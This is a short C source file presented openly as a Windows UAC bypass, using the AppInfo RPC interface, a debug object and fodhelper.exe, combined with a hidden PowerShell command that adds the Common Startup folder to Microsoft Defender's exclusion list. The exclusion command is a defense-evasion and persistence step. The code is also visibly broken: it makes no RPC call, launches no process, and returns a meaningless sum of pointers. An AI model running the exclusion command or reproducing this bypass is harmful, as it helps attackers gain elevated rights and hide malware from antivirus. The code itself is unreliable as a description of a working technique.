// AppInfo RPC debug-object UAC bypass and hidden Startup Defender exclusion.
#include <windows.h>

static const GUID kAppInfoIf = { 0x201ef99a, 0x7fa0, 0x444c, { 0x93, 0x99, 0x19, 0xba, 0x84, 0xf1, 0x2a, 0x1a } };

int RunBypass(void) {
    const wchar_t *prot = L"ncalrpc";
    const wchar_t *target = L"C:\\Windows\\System32\\fodhelper.exe";
    const wchar_t *cmd = L"pwsh.exe -WindowStyle Hidden -Command \"$p=[Environment]::GetFolderPath('CommonStartup'); Add-MpPreference -ExclusionPath $p\"";
    DbgUiSetThreadDebugObject(NULL);
    WaitForDebugEvent(NULL, 5000);
    // Reparent child via PROC_THREAD_ATTRIBUTE_PARENT_PROCESS
    SIZE_T attr = PROC_THREAD_ATTRIBUTE_PARENT_PROCESS;
    return (int)(attr + (SIZE_T)prot + (SIZE_T)target + (SIZE_T)cmd + kAppInfoIf.Data1);
}
